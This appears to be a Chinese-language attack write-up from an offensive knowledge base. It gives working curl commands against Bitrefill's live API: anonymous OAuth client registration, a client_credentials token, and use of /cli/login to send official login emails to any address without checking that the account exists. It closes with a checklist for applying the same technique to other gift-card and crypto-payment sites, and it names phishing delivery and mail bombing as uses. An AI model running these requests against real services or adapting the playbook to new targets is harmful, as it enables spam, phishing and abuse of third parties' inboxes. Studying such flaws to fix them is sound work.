# Bitrefill /cli/login 零认证登录邮件触发（匿名 OAuth DCR → client_credentials）

## 一句话
`POST https://api.bitrefill.com/cli/login` 只要求一个 Bearer 令牌是"本租户签发的 client_credentials 令牌"，
**既不校验调用方是否具备用户身份，也不校验 email 是否已注册**；而该令牌零凭据可得
（MCP 的 OAuth 授权服务器公开了 RFC 7591 动态客户端注册，且 `token_endpoint_auth_method` 允许 `none`）。

## 前置条件
- 任意可出网环境（美国出口可减少地域噪声，非必需）
- 无需 Bitrefill 账号 / Cookie / 邀请码 / 已有 client_id
- curl（HTTP/2）+ `cmp`/`shasum`

## 复现步骤

### 0) 出口自检（可选）
```bash
curl -sS https://www.bitrefill.com/cdn-cgi/trace | grep -E '^(ip|loc|colo)='
```

### 1) 授权服务器元数据暴露匿名注册端点
```bash
curl -sS https://api.bitrefill.com/.well-known/oauth-authorization-server/oauth/mcp
```
判据（响应里必须同时出现，缺一这条链不成立）：
- `"registration_endpoint":"https://api.bitrefill.com/oauth/mcp/register"`
- `"token_endpoint":"https://api.bitrefill.com/oauth/mcp/token"`
- `"token_endpoint_auth_methods_supported":[... ,"none"]`
- `"grant_types_supported":[... ,"client_credentials"]`

配套的受保护资源元数据也可读（用来反查 authorization_servers）：
```bash
curl -sS https://api.bitrefill.com/.well-known/oauth-protected-resource
# 200 -> {"resource":"https://api.bitrefill.com/","authorization_servers":["https://api.bitrefill.com/oauth/mcp"],"scopes_supported":["mcp","cli"], ...}
```

### 2) 零凭据匿名注册客户端（RFC 7591 DCR，决定性一步）
```bash
curl -sS -i -X POST https://api.bitrefill.com/oauth/mcp/register \
  -H 'Content-Type: application/json' \
  -d '{"client_name":"Bitrefill CLI",
       "redirect_uris":["http://127.0.0.1:8098/callback"],
       "token_endpoint_auth_method":"none",
       "grant_types":["client_credentials","authorization_code","refresh_token"],
       "response_types":["code"],
       "scope":"mcp cli"}'
```
实测：`HTTP/2 201`，约 261B
```json
{"client_id":"<CLIENT_ID>","redirect_uris":["http://127.0.0.1:8098/callback"],
 "grant_types":["client_credentials","authorization_code","refresh_token"],
 "scope":"mcp cli","client_name":"Bitrefill CLI","token_endpoint_auth_method":"none"}
```
无任何账号、邀请、白名单、初始访问令牌（IAT）前置。

### 3) 换 client_credentials 令牌（不含任何用户身份）
```bash
curl -sS -X POST https://api.bitrefill.com/oauth/mcp/token \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=client_credentials' \
  --data-urlencode "client_id=$CID" \
  --data-urlencode 'resource=https://api.bitrefill.com/mcp' \
  --data-urlencode 'scope=mcp cli'
```
实测：`HTTP/2 200`，约 121B
```json
{"access_token":"<REDACTED>","token_type":"bearer","expires_in":21600,"scope":"mcp cli"}
```
注意：这是**纯客户端身份令牌**，`client_credentials` 授权型按定义不携带 user 主体。

### 4) 核心：匿名令牌被 /cli/login 全额接受，对任意邮箱触发官方登录信
```bash
curl -sS -i -X POST https://api.bitrefill.com/cli/login \
  -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$ANY_EMAIL\",\"accessToken\":\"$TOK\"}"
```
实测：`HTTP/2 200`，74B
```json
{"message":"An email has been sent to you with a link for you to log in."}
```
响应头仅有 `x-robots-tag: noindex` / `x-content-type-options: nosniff`，
**无** `challenge_type` / `next_step` / `browser_url`，**无** captcha 前置。

### 5) 无账号存在性校验的差分对照（必做，否则不能下结论）
同一令牌、同一出口、间隔十余秒，把 email 换成绝对不存在的地址重打一次：
```bash
curl -sS -o a.json -w '%{http_code} %{size_download}\n' -X POST https://api.bitrefill.com/cli/login \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d "{\"email\":\"real-account@example.com\",\"accessToken\":\"$TOK\"}"
curl -sS -o b.json -w '%{http_code} %{size_download}\n' -X POST https://api.bitrefill.com/cli/login \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d "{\"email\":\"zz9q7x4k2m1v8p3t@nonexistent.example\",\"accessToken\":\"$TOK\"}"
cmp a.json b.json && echo IDENTICAL_BYTES
shasum -a 256 a.json b.json
```
实测：两次均 `200 / 74B`，`cmp` 返回 **IDENTICAL_BYTES**，sha256 完全相同
⇒ 服务端不查邮箱是否注册、是否属于本客户端，一律受理并回同一文案。

## 附属观察：该匿名令牌不是废令牌
```bash
curl -sS -X POST https://api.bitrefill.com/mcp \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":2,"method":"tools/list","params":{}}'
```
实测：200，16883B，**7 个工具**：
`get-product-details` / `search-products` / **`buy-products`** / `get-invoice-by-id` /
`search_help_articles` / `get_help_article` / `list_help_articles`
（持真实账号 Personal key 时为 12 个工具 —— 数量差即"无用户身份"的直接旁证。）

## 影响边界（实测口径，别夸大）
- `buy-products` 用该匿名令牌调用 → 200
  `"error: Paying with account balance requires you to be logged in / code: INVALID_INPUT"`
  ⇒ 无用户身份，无法建单、无法余额付款，**不构成零元下单，也不构成账号接管**。
- `get-invoice-by-id{invoice_id=<全零 uuid>}` → 200 `"error: Invoice not found / code: RESOURCE_NOT_FOUND"`
  ⇒ 需已知真实订单 uuid 才有进一步可能，本条未展开。
- **未取得任何真实登录码/magic link**：自建临时邮箱 4 分钟内轮询 8 次，新信 0 封（仅开局欢迎信）。
  因此"拿到码 → 接管账号"这一环**未成立**，本条不作此主张。
- 频控实测：`/cli/verify` 对自己邮箱连打 6 次错码，全部 `400 / 27B {"message":"Invalid code."}`
  （无 attempts remaining、无锁定）；第 7 发转 `429 {"status":"rate_limit_reached",...}`；
  换成完全无关的新邮箱仍**立刻 429 且响应逐字节相同**
  ⇒ 429 是按 client/IP 的请求配额，**不随 email 变化**。
  "配额换客户端即可重置"（重新 DCR 注册新 client）是合理推断但**本轮未实测**，不写进结论。

## 定级理由（medium 而非 high）
确凿事实 = 「零账号 → 匿名 client_credentials 令牌 → 可对任意邮箱触发官方域登录邮件且无存在性校验」，
可被用作高可信度钓鱼投递、邮件轰炸、以及以官方域名消耗发信信誉的原语。
但 ① 未取得真实码、未证明可接管任何账号；② 令牌无用户身份，业务写操作被
`requires you to be logged in` 拦死；③ 无读取他人数据的直接证据 → medium。

## 证伪条件（复用到新目标时先跑这两条）
1. `POST /oauth/mcp/register` 无凭据返回 401/403 而非 201 → "匿名注册"不成立。
2. 用匿名 `client_credentials` 令牌打 `/cli/login` 返回 401/403 → "匿名令牌可触发"不成立。
3. 第 5 步差分非 IDENTICAL_BYTES（存在性响应有分化）→ 只能算账号枚举 oracle，不能算无差别触发。

## 同族打法的迁移清单（礼品卡/加密支付站通用）
1. `GET /.well-known/oauth-authorization-server*` 与 `/.well-known/oauth-protected-resource*`
   扫 `registration_endpoint` + `token_endpoint_auth_methods_supported 含 none` + `grant_types 含 client_credentials` 三者同现。
2. 在 JS/CLI/文档里找专用登录端点形态：`/cli/login`、`/api/cli/login`、`/device/login`、`/agent/login`、
   `/api/auth/send-verification-email`（同族已入库案例：kb#863 Better-Auth 的邮件触发端点未纳入 Turnstile 闸门）。
3. 判据永远是三件套：① 令牌确由匿名路径取得；② 目标端点接受该令牌；③ 注册/未注册邮箱响应逐字节相同。
4. 别把"触发成功"写成"接管成功"——必须另证能收到信并兑换会话。